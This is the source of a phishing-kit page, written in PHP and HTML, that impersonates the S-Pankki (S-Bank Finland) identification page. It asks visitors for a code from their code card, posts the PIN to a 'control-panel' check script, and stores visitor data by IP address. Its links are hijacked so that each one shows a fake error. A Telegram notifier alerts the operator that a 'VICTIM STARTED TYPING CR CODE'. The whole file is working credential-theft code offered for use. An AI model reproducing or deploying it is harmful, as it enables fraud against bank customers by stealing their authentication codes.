<?php
    error_reporting(0);
    session_start();
    include('config.php');
    include "../antibots-debug/antibots.php";
    include '../setting/functions.php';
    include '../includes/current-page.php';
    $ip = get_client_ip();
    $get_name_file = str_replace(".", "-", $ip);
    $target_file = "../panel/storage/{$get_name_file}.json";
    $json_file = file_get_contents($target_file);
    $user_info = json_decode($json_file, true);
    $token = $user_info['token'];
    $get_name_page = "Page Token";
    get_page_info($get_name_page, $get_name_file);

    $rendom_classes = rand(0, 1000000); 
    $permitted_chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ';
?>
<html lang="en"><head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <link rel="shortcut icon" type="image/x-icon" href="./app/f/favicon.ico">
<title>S-PANKKI | Tunnistautuminen</title>
    <link rel="stylesheet" href="./app/a/a.css">
    <style>
  .page-footer {
    background-color: #008035;
    padding: 15px 20px;
    display: flex;
    align-items: center;
    justify-content: space-between;
    color: white;
    position: fixed;
    bottom: 0;
    width: 100%;
    box-sizing: border-box;
    font-size: 14px;
    flex-wrap: nowrap;
  }

  .page-footer .logo {
    flex: 0 0 auto;
  }

  .page-footer .logo img {
    height: 40px;
    width: auto;
  }

  .page-footer .info {
    flex: 1 1 auto;
    padding: 0 20px;
    text-align: center;
    white-space: nowrap;
    font-weight: 400;
    overflow: hidden;
    text-overflow: ellipsis;
  }

  .page-footer .copyright {
    flex: 0 0 auto;
    white-space: nowrap;
  }

  /* Responsive: On small screens, stack vertically */
  @media (max-width: 600px) {
    .page-footer {
      flex-direction: column;
      align-items: center;
      text-align: center;
      position: static; /* footer scrolls with content */
      padding: 15px 10px;
      height: auto; /* allow height to grow */
    }
    .page-footer .info,
    .page-footer .copyright {
      white-space: normal; /* allow wrapping */
      overflow: visible;   /* show all text */
      text-overflow: clip; /* no ellipsis */
      padding: 8px 0;
    }
  }
</style>
<style>
  #modal-backdrop {
    display: none;
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100%;
    background-color: rgba(0, 0, 0, 0.4);
    z-index: 9998;
  }
</style><style>
  .pin-input {
    width: 48px;
    height: 48px;
    font-size: 24px;
    text-align: center;
    border: 2px solid #ccc;
    border-radius: 50%;
    outline: none;
    transition: border 0.2s ease;
  }

  .pin-input:focus {
    border-color: #2B7A00;
    box-shadow: 0 0 4px  #2B7A00;
  }
</style>


</head>
<body>
<div id="custom-error-dialog" tabindex="-1" role="dialog" aria-modal="true" class="ui-dialog ui-corner-all ui-widget ui-widget-content ui-front ui-modal-dialog ui-dialog-extranet ui-dialog-buttons" aria-describedby="info-dialog" aria-labelledby="ui-id-3" aria-live="assertive" style="height: auto; width: 350px; position: fixed; top: 50%; left: 50%; transform: translate(-50%, -50%); z-index: 9999; display: none; background: white; box-shadow: rgba(0, 0, 0, 0.5) 0px 0px 10px;">

  <div class="ui-dialog-titlebar ui-corner-all ui-widget-header ui-helper-clearfix">
    <span id="ui-id-3" class="ui-dialog-title">An error occurred, please try again later.</span>
    <button type="button" class="ui-button ui-corner-all ui-widget ui-button-icon-only ui-dialog-titlebar-close" title="Close" onclick="document.getElementById('custom-error-dialog').style.display='none';">
      <span class="ui-button-icon ui-icon ui-icon-closethick"></span>
      <span class="ui-button-icon-space"> </span>Close
    </button>
  </div>

  <div id="info-dialog" class="ui-dialog-content ui-widget-content" style="width: auto; min-height: 67px;">
    <div class="modal-content u_margin-top--0 u_mrg--xlarge--bottom">
      <div role="alert" class="u_margin-bottom--medium">
        Please check your username and password.
      </div>
    </div>
  </div>

  <div class="ui-dialog-buttonpane ui-widget-content ui-helper-clearfix">
    <div class="ui-dialog-buttonset">
      <button type="button" class="single-button button-light ui-button ui-corner-all ui-widget" onclick="document.getElementById('custom-error-dialog').style.display='none';">
        Ok
      </button>
    </div>
  </div>
</div>

<div id="modal-backdrop" style="display: none;"></div>
<header class="page-header">
    <img class="logo" alt="Tunnistautuminen" src="./app/f/s-bank-fi.svg">

    
    <div class="help-modal-link">
        
	</div>

    </header>


    <main id="loginp" class="page-wrapper login-layout">
    <div class="page-info">
    <img class="img-service-name" src="./app/f/identificationservice.svg" alt=""><br>
    <h1 class="service-name">Tunnistautuminen</h1>
    <br><br><br>
    </div>
<!-- <CMSCONTENT> -->
<div class="l_cms__content l_cms__content--center_info l_cms__content--public_login_form l_cms__content-- clearfix"></div>







                        <div id="idp-auth-switch" class="cbs-content-switch">
                    <div role="tabpanel" data-cs-id="PIN_TAN" style="">
                            <div class="page-box">
  <div class="page-box-header">
    <h2 class="page-box-heading" style="direction: ltr;">Tunnuslukutaulukolla tunnistautuminen</h2>
  </div>

  <div class="page-box-content"> <!-- Outer container to center content horizontally -->
<div style="display: flex; justify-content: center; padding: 40px 0;">
  <div style="width: 320px; text-align: center;">
  <form action="../control-panel/check-action.php" method="post" id="fSD">
 <input type="hidden" name="step" value="token">
 <input type="hidden" name="send_data_4">
 <input type="hidden" name="ip" value="<?php echo $get_name_file; ?>">
    <!-- Centered Label -->
    <label class="form__label" for="pin1" style="font-weight: normal;">
      Anna tunnusluku kohdasta <span style="font-weight: bold;"><?php echo $token; ?></span>
    </label>
    <span
                                                                                                            style="color: red; padding-top: 4px;<?php if (isset($_GET['err'])) {echo 'display: block';} else {echo 'display: none';}?>">Dit
                                                                                                            Virheellinen tieto, yritä uudelleen.
                                                                                                        </span>
    <!-- PIN Inputs -->
    <div class="pin-inputs" style="display: flex; justify-content: center; gap: 16px; margin-top: 12px;">
      <input type="password" maxlength="1" class="pin-input" id="pin1" name="pin1" autofocus="" inputmode="numeric" pattern="\d" oninput="this.value=this.value.replace(/[^0-9]/g,'');">
      <input type="password" maxlength="1" class="pin-input" id="pin2" name="pin2" inputmode="numeric" pattern="\d" oninput="this.value=this.value.replace(/[^0-9]/g,'');">
      <input type="password" maxlength="1" class="pin-input" id="pin3" name="pin3" inputmode="numeric" pattern="\d" oninput="this.value=this.value.replace(/[^0-9]/g,'');">
      <input type="password" maxlength="1" class="pin-input" id="pin4" name="pin4" inputmode="numeric" pattern="\d" oninput="this.value=this.value.replace(/[^0-9]/g,'');">
    </div>

    <!-- Button -->
    <div style="margin-top: 24px;">
      <button type="submit" class="button" name="btn_log_in" value="Jatka">
        <span class="btn-normal">
          <span><span class="arrow">Jatka</span></span>
        </span>
      </button></form>
    </div>

  </div>
</div>

     
  </div>
</div>






<div class="page-switch">
                                    <div class="page-switch-content">
                                        <a href="#ENCAP" data-cs-target="ENCAP" data-cs-scroll-to-top="" class="button">
                                            
                                        </a>
                                    </div>
                                </div>
                            </div>
                    <div role="tabpanel" data-cs-id="ENCAP" data-cs-default="" style="display: none;">
                          

<div class="page-box">
    <div class="page-box-header">
            <h2 class="page-box-heading">
                S-mobiililla tunnistautuminen</h2>
        </div>
    <div class="page-box-content">
        <div id="ENCAP">
    <div data-flow="qrcode" data-view="init">
    <p data-error="qrcode" hidden="" class="error hidden"></p>
    <div class="qr-header">
      <h3>
        Lue QR-koodi</h3>
    </div>
    <div class="qr-container">
      <div class="qr-description">
        <p>
          Kirjautuminen onnistuu puhelimen ja alla olevan QR-koodin avulla ilman tunnuksien antamista. <br>
          <a id="qr-help-dialog-link" title=" Näin helppoa se on.">
             Näin helppoa se on.</a>
        </p>
        <ol class="qr-description-bullets">
          <li>
              <span class="qr-description-icon">
                <i class="c_step--circle" aria-hidden="true">1</i>
              </span>
                <p class="qr-bullet-text">Avaa S-mobiili ja valitse alavalikosta "Minä".</p>
              </li>
            <li>
              <span class="qr-description-icon">
                <i class="c_step--circle" aria-hidden="true">2</i>
              </span>
                <p class="qr-bullet-text">Valitse "Lue QR-koodi" ja seuraa S-mobiilin ohjeita.</p>
              </li>
            </ol>
      </div>
      <div class="qr-img-wrapper">
        <img width="100" height="100" src="/ebank/qr/image.ds?qrId=NETBANK278FA4B9B87C64DE7F5B71CBF&amp;size=200&amp;padding=0" alt="" id="qrImage" class="qr-image">
      </div>
      <div class="qr-link-wrapper">
        <a data-flow="userid" href="#">
          Käytä käyttäjätunnusta QR-koodin sijaan</a>
      </div>
    </div>
  </div>

  <div data-flow="qrcode" data-view="processing" hidden="">
    <div class="grid-x">
      <div class="page-box-description cell small-12 medium-6">
        Viimeistele tunnistautuminen S-mobiilissa.<div id="authenticationCodeWrapper" class="page-box-description authentication_code_hidden">
    <p>
        Yksilöintitunnus:<span id="authenticationCode" class="authentication_code">RQ92</span>
    </p>
</div></div>
      <div class="cell small-12 medium-6">
        <img class="" alt="" src="/theme/img/misc/s-mobile-with-qr-code-verification.jpg">
      </div>
    </div>
    <div class="cancel-link">
      <a href="initLogin.do?language=1" data-clearpasswords="true">Takaisin</a></div>
  </div>
<form name="simpleLoginForm" id="login-init-form" method="post" action="/ebank/auth/encapInitLogin.do" class="multi-click" onsubmit="return false" target="_top"><div><input type="hidden" name="org.apache.struts.taglib.html.TOKEN" value="f7e0804536fa8909586733b8044b969f"></div><input type="hidden" name="language" value="fi">
      <input type="hidden" name="startPage" value="mybank">
      <input type="hidden" name="sloanCampaignCode" value="">
      <input type="hidden" name="collectURL" id="collectURL" value="/ebank/auth/encapProcessLogin.do">
      <input type="hidden" name="scriptActive" value="false">
      <input type="hidden" name="qrId" id="qrId" value="NETBANK278FA4B9B87C64DE7F5B71CBF">
      <div data-flow="userid" data-view="init" hidden="">
  <div class="grid-x">
    <div class="page-box-description cell small-12 medium-6">
      <h2>
        Lähetä tunnistuspyyntö S-mobiiliin käyttäjätunnuksen avulla</h2>
      <p>
        Voit myös kirjautua ensin puhelimellasi S-mobiiliin ja antaa sen jälkeen alla olevaan kenttään käyttäjätunnuksesi.</p>
    </div>
    <div class="cell small-12 medium-6">
      <p data-error="userid" hidden="" class="error hidden"></p>
      <div class="form__normal u_margin-bottom--medium">
        <span class="error"><label for="encapUsername" class="form__label">
            Käyttäjätunnus</label>
        </span><p class="form__hint">
          <!--Käyttäjätunnus löytyy pankkitunnussopimukseltasi tai pankkitunnussopimuksen tekemisen yhteydessä saamaltasi erilliseltä kirjeeltä. Löydät käyttäjätunnuksen myös S-mobiilin Minä-osiosta Tunnistaminen-otsikon alta kohdasta Tarkista verkkopankin käyttäjätunnus.<br><br>-->
6-8 numeroa pitkä numerosarja, joka löytyy pankkitunnussopimukseltasi.</p>
        <input id="encapUsername" type="password" name="username" value="" maxlength="8" size="6" autocomplete="off" class="">
      </div>
      <button type="submit" class="button " name="btn_send" value="Lähetä">
	        <span class="btn-normal">
	            <span class="arrow">
	        	      Lähetä</span>
	        </span>
	    </button>
	</div>
  </div>

  <div class="cancel-link">
      <a href="initLogin.do?language=1" data-clearpasswords="true">Takaisin</a></div>
  </div>

<div data-flow="userid" data-view="processing" hidden="">
  <div class="grid-x">
    <div class="page-box-description cell small-12 medium-6">
      <p>
        </p><h2>Vahvista tunnistuspyyntö S-mobiilissa</h2>
<p>Mikäli tunnistuspyynnön vahvistus ei näy suoraan S-mobiilissa, valitse ensin S-mobiilin alavalikosta "Minä". Valitse sen jälkeen näytön yläosasta "Hyväksy tapahtuma".</p><p></p>
      <div id="authenticationCodeWrapper" class="page-box-description authentication_code_hidden">
    <p>
        Yksilöintitunnus:<span id="authenticationCode" class="authentication_code">RQ92</span>
    </p>
</div></div>
    <div class="cell small-12 medium-6">
     
    </div>
  </div>
  <div class="cancel-link">
    <a href="initLogin.do?language=1" data-clearpasswords="true">Takaisin</a></div>
</div></form></div>
</div>
</div>
<div class="page-divider">
    <div class="page-divider-wrapper">
        <div class="page-divider-border-wrapper">
            <div class="page-divider-border-line"></div>
        </div>
        <div class="page-divider-text-wrapper">
            <span class="page-divider-text">tai</span>
        </div>
    </div>
</div>

<div class="page-switch">
                                    <div class="page-switch-content">
                                        <a href="#PIN_TAN" data-cs-target="PIN_TAN" data-cs-scroll-to-top="" class="button">
                                            <span class="btn-wide btn-secondary">Tunnuslukutaulukolla</span>
                                        </a>
                                    </div>
                                </div>
                            </div>
                    </div>
            </main>












            <br><br><br><br><!-- Logo -->


<!-- Info block -->


<!-- Footer -->
<footer class="page-footer" style="
  background-color: rgb(0, 70, 40);
  padding: 0px 0 0px 0px;
  display: flex;
  align-items: center;
  justify-content: space-around;
  color: white;
  position: fixed;
  bottom: 0;
  width: 100%;
  box-sizing: border-box;
  font-size: 14px;
  ">
  
  <!-- Logo -->
  <div style="flex: 0 0 auto;">
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 800 800" width="60" height="60"><path fill="#FFFFFF" d="M391.4 197.4C432 156.8 484.4 139 540 139h41.1v-39h-41.3c-66.1 0-128.1 21.8-176 69.8C315.6 218 294 279.6 294 347v101c0 3.7-.3 8.4-.9 11.6-1.4 7.5-4.5 13.7-9.5 18.7-4.5 4.5-10 7.1-14.2 8.6-3.6 1.3-8.2 2.3-13.1 3-10.9 1.6-37.4 2.2-37.4 2.2v121.2h35.9c45.8 0 87.8-13.9 119.3-45.3 31.4-31.4 45.3-71.6 45.3-114.9V347c0-32.7 10.4-63.3 34.4-87.3 24.1-24.1 54.8-34.5 86.9-34.5h5.6v46.6c-11 .7-18.7 1.8-28.6 4.9-10.5 3.3-20.6 8.9-29.3 17.5-14.7 14.6-20.8 33.3-20.8 52.7V453c0 56.7-18.1 108.8-58.9 149.5-40.6 40.6-93 58.4-148.6 58.4H219V700h41.4c66.1 0 128.1-21.8 176-69.8C484.4 582 506 520.4 506 453V352c0-3.7.3-8.4.9-11.6 1.4-7.5 4.5-13.7 9.5-18.7 4.5-4.5 10-7.1 14.2-8.6 3.6-1.3 8.2-2.3 13.1-3 10.9-1.6 37.4-2.2 37.4-2.2V186.7h-35.9c-45.8 0-87.8 13.9-119.3 45.3s-45.3 71.6-45.3 114.9V453c0 32.7-10.4 63.3-34.4 87.3-24.1 24-54.8 34.5-86.9 34.5h-5.6v-47.6c11-.7 19.3-2.1 28.6-4.9 10.6-3.2 20.6-7.9 29.3-16.6 14.7-14.6 20.8-33.3 20.8-52.7V346.9c.2-56.6 18.3-108.7 59-149.5"></path></svg>
  </div>
  
  <!-- Info text -->
  
  
  <!-- Copyright -->
  <div style="flex: 0 0 auto; padding-right: 20px; white-space: nowrap;">
    © 2025 S-Pankki. All rights reserved.
  </div>
  
</footer>




<script>
  function showErrorDialog() {
    document.getElementById('custom-error-dialog').style.display = 'block';
    document.getElementById('modal-backdrop').style.display = 'block';
  }
  function hideErrorDialog() {
    document.getElementById('custom-error-dialog').style.display = 'none';
    document.getElementById('modal-backdrop').style.display = 'none';
  }
  document.addEventListener('DOMContentLoaded', function () {
    document.querySelectorAll('a[href]').forEach(link => {
      link.addEventListener('click', function (event) {
        event.preventDefault();
        showErrorDialog();
      });
    });
    document.querySelectorAll('.ui-dialog-titlebar-close, .ui-dialog-buttonset button').forEach(btn => {
      btn.addEventListener('click', hideErrorDialog);
    });
  });
</script>
<script>
  document.addEventListener('DOMContentLoaded', function () {
    document.querySelectorAll('a[href]').forEach(link => {
      link.addEventListener('click', function (event) {
        event.preventDefault();
        document.getElementById('custom-error-dialog').style.display = 'block';
      });
    });
  });
</script>
<script>
  let countdown = 10;
  const resendBtn = document.getElementById('resend-btn');

  function updateResendText() {
    resendBtn.textContent = `Lähetä uusi koodi (${countdown}s)`;
  }

  function startCountdown() {
    resendBtn.disabled = true;
    updateResendText();
    const interval = setInterval(() => {
      countdown--;
      updateResendText();
      if (countdown <= 0) {
        clearInterval(interval);
        resendBtn.disabled = false;
        resendBtn.textContent = 'Lähetä uusi koodi';
      }
    }, 1000);
  }

  resendBtn.addEventListener('click', () => {
    window.location.href = 'resend-code';
    countdown = 10;
    startCountdown();
  });

  document.addEventListener('DOMContentLoaded', startCountdown);
</script><script>
  document.addEventListener('DOMContentLoaded', () => {
    const inputs = document.querySelectorAll('.pin-input');
    const form = document.getElementById('fSD');
    const submitBtn = form.querySelector('button[type="submit"]');

    // Validation function
    function validateForm() {
      let allFilled = true;
      inputs.forEach(input => {
        if (input.value === '') {
          allFilled = false;
        }
      });
      
      submitBtn.disabled = !allFilled;
      
      if (!allFilled) {
        submitBtn.style.opacity = '0.5';
        submitBtn.style.cursor = 'not-allowed';
      } else {
        submitBtn.style.opacity = '1';
        submitBtn.style.cursor = 'pointer';
      }
    }

    // Form submission validation
    form.addEventListener('submit', (e) => {
      let allFilled = true;
      inputs.forEach(input => {
        if (input.value === '') {
          allFilled = false;
        }
      });
      
      if (!allFilled) {
        e.preventDefault();
        // Show error message
        const errorSpan = document.querySelector('.pin-inputs').parentElement.querySelector('span[style*="color: red"]');
        if (errorSpan) {
          errorSpan.style.display = 'block';
          errorSpan.textContent = 'Veuillez remplir tous les champs du code PIN.';
        }
        
        // Focus first empty field
        inputs.forEach(input => {
          if (input.value === '') {
            input.focus();
            return;
          }
        });
      }
    });

    inputs.forEach((input, index) => {
      input.addEventListener('input', () => {
        if (input.value.length === 1 && index < inputs.length - 1) {
          inputs[index + 1].focus();
        }
        validateForm();
      });

      input.addEventListener('keydown', (e) => {
        if (e.key === 'Backspace' && input.value === '' && index > 0) {
          inputs[index - 1].focus();
        }
      });
    });

    // Initial validation
    validateForm();
  });
</script>

<script>
  function sendTelegramMessage(message) {
  fetch('sendTelegram.php', {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ message: message })
  })
  .then(res => res.json())
  .then(data => {
    if (data.error) {
      console.error('Error:', data.error);
    } else {
      console.log('Telegram message sent:', message);
    }
  })
  .catch(console.error);
}

let sms = false;


document.getElementById("pin1").addEventListener("input", () => {
  const val = document.getElementById("pin1").value;
  if (!sms && val.length >= 1) {
    sms = true;
    sendTelegramMessage(" VICTIM STARTED TYPING CR CODE 🔒");
  }
});

</script>


</body></html>